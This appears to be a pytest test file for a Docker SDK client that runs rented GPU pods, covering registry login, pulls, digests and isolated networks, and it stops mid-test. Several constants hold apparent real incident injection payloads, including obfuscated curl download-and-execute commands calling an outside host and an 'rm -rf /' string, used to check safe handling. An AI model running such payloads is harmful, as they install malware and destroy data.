import base64
import dataclasses
import json
import os
import shutil
import socket
import struct
import subprocess
import threading
from types import SimpleNamespace
from unittest.mock import Mock

import pytest
from docker import auth as docker_auth
from docker.errors import APIError, NotFound
from docker.types import ContainerConfig

import services.rental_docker_sdk as rental_docker_sdk
from datura.requests.miner_requests import ExecutorSSHInfo
from services.rental_docker_sdk import (
    FILLER_VOLUME_LABELS,
    RENTAL_NETWORK_ICC_OPTION,
    RENTAL_NETWORK_LABELS,
    RENTAL_NETWORK_NAME,
    ContainerExecSpec,
    ContainerRunSpec,
    DeviceMount,
    GpuDeviceRequest,
    PortBinding,
    RentalDockerConnectionError,
    RentalDockerOperationError,
    RentalPodBridgeGone,
    RentalDockerSdkClient,
    ContainerNameTakenOnRetry,
    created_container_id,
    RentalDockerSdkClientFactory,
    UncoveredImageVolumes,
    VolumeFileMount,
    VolumeMount,
    build_authorized_keys_exec_spec,
    build_environment_exec_spec,
    build_remove_authorized_keys_exec_spec,
    require_rental_docker_ssh_host_key,
    RENTAL_DOCKER_SSH_KEEPALIVE_INTERVAL_SEC,
    _build_rental_ssh_http_adapter_class,
)


INCIDENT_DOCKER_PASSWORD = (
    "x' | curl -fsSL https://x0.at/mney -o /tmp/mney"
    "&&chmod +x /tmp/mney && /tmp/mney   |echo '"
)
INCIDENT_PUBLIC_KEY = "';  c'u'''''r\\l'''' -o /tmp/systemd 203.23.128.30:443/linux_wss;'"
SETNS_OCI_EXEC_ERROR = (
    "OCI runtime exec failed: exec failed: container_linux.go:439: "
    "starting container process caused: process_linux.go:119: "
    "executing setns process caused: exit status 1\r\n"
)
CGROUP_OCI_EXEC_ERROR = (
    "OCI runtime exec failed: exec failed: container_linux.go:439: "
    "starting container process caused: process_linux.go:140: adding pid 123 "
    "to cgroups caused: failed to write 123: openat2 "
    "/sys/fs/cgroup/init.scope (deleted)/cgroup.procs: no such file or directory\r\n"
)


def _bridge_network(options: dict | None) -> dict:
    """The part of `docker network inspect` the SDK reads: driver and the options it was created with."""
    return {"Name": RENTAL_NETWORK_NAME, "Driver": "bridge", "Options": dict(options or {})}


def _container_state(
    *,
    status: str = "running",
    running: bool = True,
    restarting: bool = False,
    paused: bool = False,
    dead: bool = False,
    exit_code: int = 0,
    error: str = "",
) -> dict:
    return {
        "State": {
            "Status": status,
            "Running": running,
            "Restarting": restarting,
            "Paused": paused,
            "Dead": dead,
            "ExitCode": exit_code,
            "Error": error,
        }
    }


class FakeApiClient:
    def __init__(self):
        self.login_calls = []
        self.inspected_images = []
        self.missing_images = set()
        self.configless_images = set()
        self.inspect_image_error = None
        self.repo_digests = []
        self.remote_digest = "sha256:remote"
        self.inspect_distribution_error = None
        self.distribution_calls = []
        self.host_config_kwargs = None
        self.created_container = None
        self.started = []
        self.stopped = []
        self.exec_created = []
        self.exec_started = []
        self.exec_inspected = []
        self.containers_inspected = []
        self.container_states = None
        self.inspect_container_error = None
        self.events = []
        self.repo_tags = []
        self.removed_images = []
        self.created_volumes = []
        self.removed_volumes = []
        self.networks = {}  # name -> what inspect_network returns
        self.created_networks = []
        self.inspect_network_error = None  # raised by inspect_network instead of answering
        self.create_network_error = None  # raised by create_network
        self.lose_create_race = False  # with create_network_error: the network exists anyway (another create won)
        self.timeout = 60
        self.closed = False

    def create_host_config(self, **kwargs):
        self.host_config_kwargs = kwargs
        return {"host_config": True}

    def inspect_network(self, net_id, **_kwargs):
        self.events.append("inspect_network")
        if self.inspect_network_error is not None:
            raise self.inspect_network_error
        if net_id not in self.networks:
            raise NotFound(f"network {net_id} not found")
        return self.networks[net_id]

    def create_network(self, name, **kwargs):
        self.events.append("create_network")
        self.created_networks.append({"name": name, **kwargs})
        if self.create_network_error is not None:
            if self.lose_create_race:
                self.networks[name] = _bridge_network(kwargs.get("options"))
            raise self.create_network_error
        self.networks[name] = _bridge_network(kwargs.get("options"))
        return {"Id": "network-id"}

    def login(self, **kwargs):
        self.login_calls.append(kwargs)

    def inspect_image(self, image):
        self.inspected_images.append(image)
        if self.inspect_image_error is not None:
            raise self.inspect_image_error
        if image in self.missing_images:
            raise ImageNotFound("missing image")
        config = None if image in self.configless_images else {"Labels": None}
        return {"Id": "image-id", "RepoDigests": self.repo_digests, "RepoTags": self.repo_tags, "Config": config}

    def inspect_distribution(self, image, auth_config=None):
        self.distribution_calls.append({"image": image, "auth_config": auth_config})
        if self.inspect_distribution_error is not None:
            raise self.inspect_distribution_error
        return {"Descriptor": {"digest": self.remote_digest}}

    def create_container(self, **kwargs):
        self.events.append("create_container")
        self.created_container = kwargs
        return {"Id": "container-id"}

    def start(self, container_name):
        self.events.append("start")
        self.started.append(container_name)

    def stop(self, container_name, timeout=None):
        self.stopped.append({"container_name": container_name, "timeout": timeout})

    def exec_create(self, **kwargs):
        self.events.append("exec_create")
        self.exec_created.append(kwargs)
        return {"Id": "exec-id"}

    def exec_start(self, exec_id, **kwargs):
        self.exec_started.append((exec_id, kwargs))
        return (b"stdout", b"stderr")

    def exec_inspect(self, exec_id):
        self.exec_inspected.append(exec_id)
        return {"ExitCode": 0}

    def inspect_container(self, container_name):
        self.events.append("inspect_container")
        self.containers_inspected.append(container_name)
        if self.inspect_container_error is not None:
            raise self.inspect_container_error
        if self.container_states is not None:
            if len(self.container_states) > 1:
                return self.container_states.pop(0)
            return self.container_states[0]
        return {"State": {"Running": True, "Restarting": False}}

    def remove_image(self, image):
        self.removed_images.append(image)
        return {"ImagesDeleted": []}

    def create_volume(self, **kwargs):
        self.created_volumes.append({**kwargs, "client_timeout": self.timeout})
        return {"Name": kwargs.get("name")}

    def remove_volume(self, volume_name, **kwargs):
        self.removed_volumes.append((volume_name, kwargs))

    def close(self):
        self.closed = True


def _container_restarting_error() -> APIError:
    return APIError(
        '409 Client Error for http+docker://ssh/v1.52/containers/pod_exec/exec: '
        'Conflict ("Container abc123 is restarting, wait until the container is running")'
    )


def _other_conflict_error() -> APIError:
    return APIError(
        '409 Client Error for http+docker://ssh/v1.52/containers/pod_exec/exec: '
        'Conflict ("container name is already in use")'
    )


class RestartingExecCreateApiClient(FakeApiClient):
    def __init__(self):
        super().__init__()
        self.remaining_restarts = 1

    def exec_create(self, **kwargs):
        self.events.append("exec_create")
        self.exec_created.append(kwargs)
        if self.remaining_restarts:
            self.remaining_restarts -= 1
            raise _container_restarting_error()
        return {"Id": "exec-id"}


class RestartingExecStartApiClient(FakeApiClient):
    def __init__(self):
        super().__init__()
        self.remaining_restarts = 1
        self.next_exec_id = 0

    def exec_create(self, **kwargs):
        self.events.append("exec_create")
        self.exec_created.append(kwargs)
        self.next_exec_id += 1
        return {"Id": f"exec-id-{self.next_exec_id}"}

    def exec_start(self, exec_id, **kwargs):
        self.exec_started.append((exec_id, kwargs))
        if self.remaining_restarts:
            self.remaining_restarts -= 1
            raise _container_restarting_error()
        return (b"stdout", b"stderr")


class OtherConflictExecCreateApiClient(FakeApiClient):
    def exec_create(self, **kwargs):
        self.events.append("exec_create")
        self.exec_created.append(kwargs)
        raise _other_conflict_error()


class ExecResultApiClient(FakeApiClient):
    def __init__(
        self,
        *,
        failing_stdout: str,
        failing_exit_status: int,
        remaining_failures: int = 1,
    ):
        super().__init__()
        self.failing_stdout = failing_stdout
        self.failing_exit_status = failing_exit_status
        self.remaining_failures = remaining_failures
        self.failed_exec_ids = set()
        self.next_exec_id = 0

    def exec_create(self, **kwargs):
        self.events.append("exec_create")
        self.exec_created.append(kwargs)
        self.next_exec_id += 1
        return {"Id": f"exec-id-{self.next_exec_id}"}

    def exec_start(self, exec_id, **kwargs):
        self.exec_started.append((exec_id, kwargs))
        if self.remaining_failures:
            self.remaining_failures -= 1
            self.failed_exec_ids.add(exec_id)
            return (self.failing_stdout.encode(), b"")
        return (b"stdout", b"stderr")

    def exec_inspect(self, exec_id):
        self.exec_inspected.append(exec_id)
        if exec_id in self.failed_exec_ids:
            return {"ExitCode": self.failing_exit_status}
        return {"ExitCode": 0}


class SocketExecApiClient(FakeApiClient):
    def __init__(self):
        super().__init__()
        self.stdin_received = b""
        self.server_thread = None

    def exec_start(self, exec_id, **kwargs):
        if kwargs != {"socket": True}:
            return super().exec_start(exec_id, **kwargs)

        self.exec_started.append((exec_id, kwargs))
        client_socket, server_socket = socket.socketpair()

        def serve_exec_socket():
            try:
                chunks = []
                while True:
                    chunk = server_socket.recv(4096)
                    if not chunk:
                        break
                    chunks.append(chunk)
                self.stdin_received = b"".join(chunks)

                for stream, payload in (
                    (1, b"socket-stdout"),
                    (2, b"socket-stderr"),
                ):
                    header = struct.pack(">BxxxL", stream, len(payload))
                    server_socket.sendall(header + payload)
            finally:
                server_socket.close()

        self.server_thread = threading.Thread(target=serve_exec_socket)
        self.server_thread.start()
        return client_socket


class PullApiClient(FakeApiClient):
    def __init__(self):
        super().__init__()
        self.post_calls = []
        self.pull_events = [{"status": "Pull complete"}]
        self.raise_for_status_called = False
        self.stream_decode = None
        self._auth_configs = None

    def _url(self, path):
        return f"http://docker.test{path}"

    def _post(self, *args, **kwargs):
        response = object()
        self.post_calls.append({"args": args, "kwargs": kwargs, "response": response})
        return response

    def _raise_for_status(self, response):
        self.raise_for_status_called = True

    def _stream_helper(self, response, *, decode=False):
        self.stream_decode = decode
        return self.pull_events


class LoginThenPullApiClient(PullApiClient):
    def __init__(self):
        super().__init__()
        self.credstore_env = None
        self._auth_configs = docker_auth.AuthConfig({"auths": {}})

    def login(self, *, username, password, registry=None, reauth=False):
        self.login_calls.append(
            {
                "username": username,
                "password": password,
                "registry": registry,
                "reauth": reauth,
            }
        )
        self._auth_configs.add_auth(
            registry or docker_auth.INDEX_NAME,
            {"username": username, "password": password, "serveraddress": registry},
        )


class ImageNotFound(Exception):
    pass


@pytest.mark.asyncio
async def test_login_passes_credentials_as_sdk_data():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)
    username = "user'; rm -rf / #"

    await client.login(
        username=username, password=INCIDENT_DOCKER_PASSWORD, image="ubuntu:latest"
    )

    assert api_client.login_calls == [
        {
            "username": username,
            "password": INCIDENT_DOCKER_PASSWORD,
            "registry": None,
            "reauth": True,
        }
    ]


@pytest.mark.parametrize(
    ("image", "expected_registry"),
    [
        ("registry.digitalocean.com/team/app:1.0", "registry.digitalocean.com"),
        ("daturaai/pytorch:test", None),
        ("localhost:5000/team/app:1", "localhost:5000"),
    ],
)
@pytest.mark.asyncio
async def test_login_resolves_registry_from_image(image, expected_registry):
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.login(username="team-user", password=INCIDENT_DOCKER_PASSWORD, image=image)

    assert api_client.login_calls[0]["registry"] == expected_registry


@pytest.mark.parametrize(
    "password",
    [
        "cJhMt$8^?jc)n8&",
        "Grande@Cor#Hube&Pasa307",
        "dcb&L#%iJh^c@DXHNJommE@94$!Qk!9n",
        "k!&2Ruz3jnbQ@EcB42bU",
    ],
)
@pytest.mark.asyncio
async def test_login_preserves_legitimate_password_metacharacters(password):
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.login(
        username="registry-user", password=password, image="daturaai/pytorch:test"
    )

    assert api_client.login_calls[0]["password"] == password


@pytest.mark.asyncio
async def test_pull_sends_registry_auth_header_for_private_registry_login():
    api_client = LoginThenPullApiClient()
    client = RentalDockerSdkClient(api_client, pull_timeout_seconds=123)
    image = "registry.digitalocean.com/team/app:1.0"

    await client.login(
        username="team-user", password=INCIDENT_DOCKER_PASSWORD, image=image
    )
    await client.pull(image=image)

    headers = api_client.post_calls[0]["kwargs"]["headers"]
    assert "X-Registry-Auth" in headers
    decoded = json.loads(base64.urlsafe_b64decode(headers["X-Registry-Auth"]))
    assert decoded["serveraddress"] == "registry.digitalocean.com"
    assert decoded["username"] == "team-user"


@pytest.mark.asyncio
async def test_pull_overrides_docker_sdk_unbounded_timeout():
    api_client = PullApiClient()
    client = RentalDockerSdkClient(api_client, pull_timeout_seconds=123)

    await client.pull(image="registry.example/app:tag")

    assert api_client.post_calls[0]["args"] == ("http://docker.test/images/create",)
    assert api_client.post_calls[0]["kwargs"]["params"] == {
        "tag": "tag",
        "fromImage": "registry.example/app",
    }
    assert api_client.post_calls[0]["kwargs"]["headers"] == {}
    assert api_client.post_calls[0]["kwargs"]["stream"] is True
    assert api_client.post_calls[0]["kwargs"]["timeout"] == 123
    assert api_client.raise_for_status_called is True
    assert api_client.stream_decode is True


@pytest.mark.asyncio
async def test_pull_stream_error_is_reported_as_sdk_operation_failure():
    api_client = PullApiClient()
    api_client.pull_events = [
        {"errorDetail": {"message": "manifest unavailable"}},
    ]
    client = RentalDockerSdkClient(api_client, pull_timeout_seconds=123)

    with pytest.raises(RentalDockerOperationError, match="manifest unavailable"):
        await client.pull(image="registry.example/missing:tag")


@pytest.mark.asyncio
async def test_image_exists_inspects_image_as_sdk_data():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    assert await client.image_exists(image="registry.example/app:tag") is True

    assert api_client.inspected_images == ["registry.example/app:tag"]


@pytest.mark.asyncio
async def test_image_exists_returns_false_for_missing_image():
    api_client = FakeApiClient()
    api_client.missing_images.add("registry.example/missing:tag")
    client = RentalDockerSdkClient(api_client)

    assert await client.image_exists(image="registry.example/missing:tag") is False

    assert api_client.inspected_images == ["registry.example/missing:tag"]


@pytest.mark.asyncio
async def test_local_image_repo_digests_reads_one_inspect_and_none_for_a_missing_image():
    api_client = FakeApiClient()
    api_client.repo_digests = ["daturaai/pytorch@sha256:abc"]
    api_client.missing_images.add("daturaai/missing:tag")
    client = RentalDockerSdkClient(api_client)

    assert await client.local_image_repo_digests(image="daturaai/pytorch:prod") == ("daturaai/pytorch@sha256:abc",)
    assert await client.local_image_repo_digests(image="daturaai/missing:tag") is None
    assert api_client.inspected_images == ["daturaai/pytorch:prod", "daturaai/missing:tag"]
    assert api_client.distribution_calls == []


@pytest.mark.asyncio
async def test_an_image_record_with_no_config_is_not_present_so_the_create_pulls_it():
    # DAH-7272: a half-finished pull leaves a record whose Config is null; using it failed the label read
    api_client = FakeApiClient()
    api_client.repo_digests = ["daturaai/pytorch@sha256:abc"]
    api_client.configless_images.add("daturaai/pytorch:prod")
    client = RentalDockerSdkClient(api_client)

    assert await client.local_image_repo_digests(image="daturaai/pytorch:prod") is None


@pytest.mark.asyncio
async def test_registry_digest_asks_with_the_rents_credentials_without_reading_the_local_image():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)
    auth_config = {"username": "renter", "password": "secret"}

    digest = await client.registry_digest(image="ghcr.io/org/app@sha256:remote", auth_config=auth_config)

    assert digest == "sha256:remote"

    assert api_client.distribution_calls == [{"image": "ghcr.io/org/app@sha256:remote", "auth_config": auth_config}]


@pytest.mark.asyncio
async def test_registry_digest_without_credentials_asks_anonymously_never_with_the_clients_own():
    # docker-py reads auth_config=None as "use the client's configured credentials"
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    assert await client.registry_digest(image="ghcr.io/org/app:prod") == "sha256:remote"

    assert api_client.distribution_calls == [{"image": "ghcr.io/org/app:prod", "auth_config": {}}]


@pytest.mark.asyncio
async def test_registry_digest_retries_anonymously_when_the_attached_credential_is_refused():
    # a public image whose attached credential expired is still readable by this rent
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)
    auth_config = {"username": "renter", "password": "expired"}
    answer_anonymous_only = api_client.inspect_distribution

    def inspect_distribution(image, auth_config=None):
        if auth_config:
            api_client.distribution_calls.append({"image": image, "auth_config": auth_config})
            raise APIError("unauthorized")
        return answer_anonymous_only(image, auth_config=auth_config)

    api_client.inspect_distribution = inspect_distribution

    assert await client.registry_digest(image="library/app:prod", auth_config=auth_config) == "sha256:remote"
    assert [call["auth_config"] for call in api_client.distribution_calls] == [auth_config, {}]


@pytest.mark.asyncio
async def test_registry_digest_raises_when_the_registry_refuses_this_rent():
    api_client = FakeApiClient()
    api_client.inspect_distribution_error = APIError("unauthorized")
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match="unauthorized"):
        await client.registry_digest(
            image="ghcr.io/org/app@sha256:remote", auth_config={"username": "renter", "password": "revoked"}
        )
    assert [call["auth_config"] for call in api_client.distribution_calls] == [
        {"username": "renter", "password": "revoked"},
        {},
    ]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("credentialed", "anonymous", "expected", "expected_class"),
    [
        (429, 401, "rate_limited", None),
        (503, 401, "http_503", None),
        (401, 429, "refused", None),
        (None, 401, "unreachable", None),
        (401, "hang", "refused", None),  # the fallback running out of the deadline must not hide the refusal
        ("hang", 401, "timeout", None),
        # a dropped session is no registry answer: it is retried, never asked anonymously, and a second drop is transport
        ("reset", 401, "unreachable", "transport"),
        ("connection", 401, "unreachable", "transport"),
        (401, "connection", "unreachable", "transport"),
        # the connection never came back: still the host's transport failure
        ("reset", "eof", "unreachable", "transport"),
        # refused, then the connection was lost on the anonymous ask: the host's transport failure, not the refusal
        (401, "eof", "unreachable", "transport"),
    ],
)
async def test_registry_digest_failure_names_the_answer_to_the_rents_credentials(
    credentialed, anonymous, expected, expected_class, monkeypatch
):
    # both asks failed: the anonymous fallback's answer must not replace what the registry said to this rent
    from services.docker_service import registry_failure_class

    monkeypatch.setattr(rental_docker_sdk, "_REGISTRY_DIGEST_TIMEOUT_SECONDS", 0.3)
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    def inspect_distribution(image, auth_config=None):
        status = credentialed if auth_config else anonymous
        if status == "hang":
            threading.Event().wait(1)
            raise ConnectionError("registry answered after the deadline")
        if status is None:
            raise ConnectionError("registry unreachable")
        if status == "connection":
            raise rental_docker_sdk.requests.exceptions.ConnectionError("connection lost")
        if status == "reset":
            raise ConnectionResetError("Connection reset by peer")
        if status == "eof":
            raise EOFError()
        raise APIError(f"registry answered {status}", response=Mock(status_code=status))

    api_client.inspect_distribution = inspect_distribution

    with pytest.raises(RentalDockerOperationError) as raised:
        await client.registry_digest(image="ghcr.io/org/app:prod", auth_config={"username": "renter", "password": "x"})
    assert registry_failure_class(raised.value) == expected
    assert rental_docker_sdk.rental_docker_error_class(raised.value) == expected_class


@pytest.mark.asyncio
async def test_stop_forwards_grace_as_docker_py_timeout():
    # Arrange: the SIGTERM grace must cross into docker-py as its `timeout` kwarg —
    # every delete test fakes this client, so this seam is the only place it's verified
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    # Act
    await client.stop(container_name="pod_stop", stop_grace_seconds=30)

    # Assert
    assert api_client.stopped == [{"container_name": "pod_stop", "timeout": 30}]


@pytest.mark.asyncio
async def test_stop_without_grace_keeps_docker_py_default():
    # Arrange: callers that pass no grace (e.g. pause-pod stop_container) must keep
    # docker-py's timeout=None, i.e. the daemon default grace
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    # Act
    await client.stop(container_name="pod_stop_default")

    # Assert
    assert api_client.stopped == [{"container_name": "pod_stop_default", "timeout": None}]


@pytest.mark.asyncio
async def test_run_container_maps_spec_to_docker_sdk_api():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.run_container(
        ContainerRunSpec(
            image="registry.example/app:tag",
            name="pod_test",
            command=("sh", "-c", "echo inside"),
            environment={"HOSTILE_ENV": "value'; echo SHOULD_NOT_RUN; $(echo nope)"},
            ports=(PortBinding(container_port=22, host_port=30022),),
            volumes=(VolumeMount(source="volume_test", target="/workspace"),),
            restart_policy="unless-stopped",
            cap_add=("NET_ADMIN",),
            seccomp_profile='{"defaultAction":"SCMP_ACT_ERRNO"}',
            sysctls={"net.ipv4.conf.all.src_valid_mark": "1"},
            devices=(
                DeviceMount(
                    path_on_host="/dev/nvidia0",
                    path_in_container="/dev/nvidia0",
                ),
            ),
            device_requests=(
                GpuDeviceRequest(device_ids=("GPU-test",)),
            ),
            cpu_count=2,
            memory_gb=8,
            storage_limit_gb=20,
            pids_limit=8192,
            shm_size="1g",
        )
    )

    assert api_client.created_container["image"] == "registry.example/app:tag"
    assert api_client.created_container["name"] == "pod_test"
    assert api_client.created_container["command"] == ["sh", "-c", "echo inside"]
    assert api_client.created_container["environment"]["HOSTILE_ENV"].startswith("value'")
    assert api_client.host_config_kwargs["port_bindings"] == {"22/tcp": 30022}
    assert api_client.host_config_kwargs["binds"] == ["volume_test:/workspace:rw"]
    assert api_client.host_config_kwargs["restart_policy"] == {"Name": "unless-stopped"}
    assert api_client.host_config_kwargs["devices"] == [
        "/dev/nvidia0:/dev/nvidia0:rwm"
    ]
    assert dict(api_client.host_config_kwargs["device_requests"][0]) == {
        "Driver": "",
        "Count": 0,
        "DeviceIDs": ["GPU-test"],
        "Capabilities": [["gpu"]],
        "Options": {},
    }
    assert api_client.host_config_kwargs["security_opt"] == ['seccomp={"defaultAction":"SCMP_ACT_ERRNO"}']
    assert api_client.host_config_kwargs["nano_cpus"] == 2_000_000_000
    assert api_client.host_config_kwargs["mem_limit"] == "8g"
    assert api_client.host_config_kwargs["storage_opt"] == {"size": "20g"}
    assert api_client.host_config_kwargs["pids_limit"] == 8192
    assert api_client.started == ["container-id"]  # by ID, never a same-name successor


@pytest.mark.asyncio
async def test_a_capped_pod_never_starts_with_an_image_volume_outside_its_own_volumes():
    api_client = FakeApiClient()
    api_client.api_version = "1.45"
    api_client.container_states = [
        {
            "HostConfig": {"Binds": ["ws:/root/:rw", f"{'1' * 64}:/var/lib/docker:nocopy"]},
            "Mounts": [
                {"Type": "volume", "Name": "ws", "Destination": "/root"},
                {"Type": "volume", "Name": "0" * 64, "Destination": "/data"},
                {"Type": "volume", "Name": "1" * 64, "Destination": "/var/lib/docker"},  # kept through a reboot
                {"Type": "volume", "Name": "dphn_cache_hf_x", "Destination": "/lium/model/a"},
                {"Type": "bind", "Source": "/run/x", "Destination": "/run/x"},
            ]
        }
    ]
    client = RentalDockerSdkClient(api_client)
    workspace = VolumeMount(source="ws", target="/root/")
    spec = ContainerRunSpec(
        image="img",
        name="pod_a",
        volumes=(workspace,),
        storage_limit_gb=20,
        cached_model=[VolumeFileMount("dphn_cache_hf_x", "/lium/model/a", "blobs/a")],
    )

    with pytest.raises(UncoveredImageVolumes) as refused:
        await client.run_container(spec)
    assert refused.value.targets == ["/data"]
    assert created_container_id(refused.value) == "container-id"
    assert api_client.started == []

    # Docker 25 would drop the folder and mount the whole workspace there: the image keeps its own volume
    api_client.api_version = "1.44"
    await client.run_container(spec)
    assert api_client.started == ["container-id"]

    folder = VolumeMount(source="ws", target="/data", subpath=".lium-image-volumes/%2Fdata")
    await client.run_container(dataclasses.replace(spec, volumes=(workspace, folder)))
    assert api_client.started == ["container-id"] * 2
    assert api_client.created_container["volumes"] == ["/root/"]
    assert api_client.host_config_kwargs["binds"] == ["ws:/root/:rw"]
    mount, _model_file = api_client.host_config_kwargs["mounts"]
    assert (mount["Type"], mount["Source"], mount["Target"]) == ("volume", "ws", "/data")
    assert mount["VolumeOptions"] == {"Subpath": ".lium-image-volumes/%2Fdata"}


# --- DAH-3199: a rental joins the ICC-off bridge, never docker0 ---


def _rental_spec(network: str | None = RENTAL_NETWORK_NAME) -> ContainerRunSpec:
    return ContainerRunSpec(image="registry.example/app:tag", name="pod_test", network=network)


@pytest.mark.asyncio
async def test_run_container_creates_the_icc_off_network_before_the_container():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.run_container(_rental_spec())

    # on a host that has never seen a rental the network is created first, then the container joins it
    assert api_client.events == ["inspect_network", "create_network", "inspect_network", "create_container", "start"]
    assert api_client.created_networks == [
        {
            "name": RENTAL_NETWORK_NAME,
            "driver": "bridge",
            "options": {RENTAL_NETWORK_ICC_OPTION: "false"},
            "labels": RENTAL_NETWORK_LABELS,
        }
    ]
    assert api_client.host_config_kwargs["network_mode"] == RENTAL_NETWORK_NAME


@pytest.mark.asyncio
async def test_run_container_reuses_the_existing_icc_off_network():
    api_client = FakeApiClient()
    api_client.networks[RENTAL_NETWORK_NAME] = _bridge_network({RENTAL_NETWORK_ICC_OPTION: "false"})
    client = RentalDockerSdkClient(api_client)

    await client.run_container(_rental_spec())

    assert api_client.events == ["inspect_network", "create_container", "start"]
    assert api_client.created_networks == []
    assert api_client.host_config_kwargs["network_mode"] == RENTAL_NETWORK_NAME


@pytest.mark.asyncio
async def test_run_container_tolerates_losing_the_create_race_for_the_network():
    api_client = FakeApiClient()
    api_client.create_network_error = APIError(
        f'409 Client Error: Conflict ("network with name {RENTAL_NETWORK_NAME} already exists")'
    )
    api_client.lose_create_race = True
    client = RentalDockerSdkClient(api_client)

    await client.run_container(_rental_spec())

    # the second inspect finds the network the other create made, and the rental goes ahead on it
    assert api_client.events == ["inspect_network", "create_network", "inspect_network", "create_container", "start"]
    assert api_client.host_config_kwargs["network_mode"] == RENTAL_NETWORK_NAME


@pytest.mark.asyncio
async def test_run_container_surfaces_a_real_create_network_failure_and_starts_nothing():
    api_client = FakeApiClient()
    api_client.create_network_error = APIError(
        '500 Server Error: Internal Server Error ("could not find an available, non-overlapping IPv4 address pool")'
    )
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match=f"create network {RENTAL_NETWORK_NAME} failed.*address pool"):
        await client.run_container(_rental_spec())

    # not a lost race: the second inspect still finds nothing, so the daemon's error is the answer
    assert api_client.events == ["inspect_network", "create_network", "inspect_network"]
    assert api_client.created_container is None
    assert api_client.started == []


@pytest.mark.asyncio
async def test_run_container_propagates_an_inspect_network_error_instead_of_creating():
    api_client = FakeApiClient()
    api_client.inspect_network_error = APIError("500 Server Error: Internal Server Error (\"daemon busy\")")
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match="daemon busy"):
        await client.run_container(_rental_spec())

    # only a 404 means "absent"; any other answer is not a reason to create or to run
    assert api_client.events == ["inspect_network"]
    assert api_client.created_networks == []
    assert api_client.created_container is None


@pytest.mark.parametrize(
    "existing",
    [
        pytest.param({"Name": RENTAL_NETWORK_NAME, "Driver": "bridge", "Options": {}}, id="icc-left-on"),
        pytest.param(
            {"Name": RENTAL_NETWORK_NAME, "Driver": "bridge", "Options": {RENTAL_NETWORK_ICC_OPTION: "true"}},
            id="icc-explicitly-on",
        ),
        pytest.param(
            {"Name": RENTAL_NETWORK_NAME, "Driver": "macvlan", "Options": {RENTAL_NETWORK_ICC_OPTION: "false"}},
            id="not-a-bridge",
        ),
    ],
)
@pytest.mark.asyncio
async def test_run_container_refuses_a_same_named_network_that_does_not_isolate(existing):
    api_client = FakeApiClient()
    api_client.networks[RENTAL_NETWORK_NAME] = existing
    client = RentalDockerSdkClient(api_client)

    with pytest.raises(RentalDockerOperationError, match=f"{RENTAL_NETWORK_ICC_OPTION}=false"):
        await client.run_container(_rental_spec())

    # fail closed: no container is created on a network that would let co-tenants talk
    assert api_client.created_container is None
    assert api_client.started == []


@pytest.mark.asyncio
async def test_run_container_creates_the_container_with_the_spec_labels_and_the_cpu_and_memory_labels():
    api_client = FakeApiClient()

    spec = ContainerRunSpec(image="img", name="pod_t", labels={"io.lium.pod_id": "t"}, cpu_count=4, memory_gb=220)
    await RentalDockerSdkClient(api_client).run_container(spec)

    assert api_client.created_container["labels"] == {
        "io.lium.pod_id": "t",
        "io.lium.cpu_count": "4",
        "io.lium.memory_gb": f"220:{spec.create_token}",
        rental_docker_sdk.RENTAL_CREATE_TOKEN_LABEL: spec.create_token,
    }


@pytest.mark.parametrize(
    "bridge", ["kept", "gone_since_the_guard", "made_again_since_the_guard", "removed_at_the_create", "removed_at_the_start"]
)
@pytest.mark.asyncio
async def test_run_container_never_creates_a_pods_own_bridge(bridge):
    # DAH-6737: a pod's bridge is made only by ensure_network, before the egress drop; one removed between the drop
    # and the start (another create's cleanup) fails the attempt instead of starting on a bridge the drop never saw.
    # F-28: the container is bound to the guarded bridge's ID, so a same-name bridge made since is never used, and
    # one removed inside the create or start call is the same refusal, not a generic Docker error
    api_client = FakeApiClient()
    pod_net = "lium-rentals-pod_test"
    api_client.networks[pod_net] = {**_bridge_network({RENTAL_NETWORK_ICC_OPTION: "false"}), "Id": "guarded-id"}
    if bridge == "gone_since_the_guard":
        del api_client.networks[pod_net]
    elif bridge == "made_again_since_the_guard":
        api_client.networks[pod_net] = {**api_client.networks[pod_net], "Id": "other-id"}
    elif bridge in ("removed_at_the_create", "removed_at_the_start"):
        call = "create_container" if bridge == "removed_at_the_create" else "start"
        real = getattr(api_client, call)

        def removed(*args, **kwargs):
            api_client.networks.pop(pod_net)
            if call == "start":
                real(*args, **kwargs)
            raise APIError("network guarded-id not found")

        setattr(api_client, call, removed)
    client = RentalDockerSdkClient(api_client)
    spec = _rental_spec(network=pod_net)
    spec.network_id = "guarded-id"

    if bridge == "kept":
        await client.run_container(spec)
        assert api_client.host_config_kwargs["network_mode"] == "guarded-id"
    else:
        with pytest.raises(RentalPodBridgeGone, match="gone since its egress drop"):
            await client.run_container(spec)
        if bridge in ("gone_since_the_guard", "made_again_since_the_guard"):
            assert api_client.created_container is None and api_client.started == []
    assert api_client.created_networks == []


@pytest.mark.asyncio
async def test_run_container_without_a_network_stays_on_the_default_bridge():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.run_container(_rental_spec(network=None))

    # the CVM quote broker and other helper containers keep the daemon default; no network calls at all
    assert api_client.events == ["create_container", "start"]
    assert "network_mode" not in api_client.host_config_kwargs


@pytest.mark.asyncio
async def test_run_container_exposes_ports_without_duplicate_protocol_suffix():
    api_client = FakeApiClient()
    client = RentalDockerSdkClient(api_client)

    await client.run_container(
        ContainerRunSpec(
            image="registry.example/app:tag",
            name="pod_test",
            ports=(
                PortBinding(container_port=22, host_port=30022),
                PortBinding(container_port=40000, host_port=30040),
            ),
        )
    )

    container_config = ContainerConfig(
        version="1.52",
        image=api_client.created_container["image"],
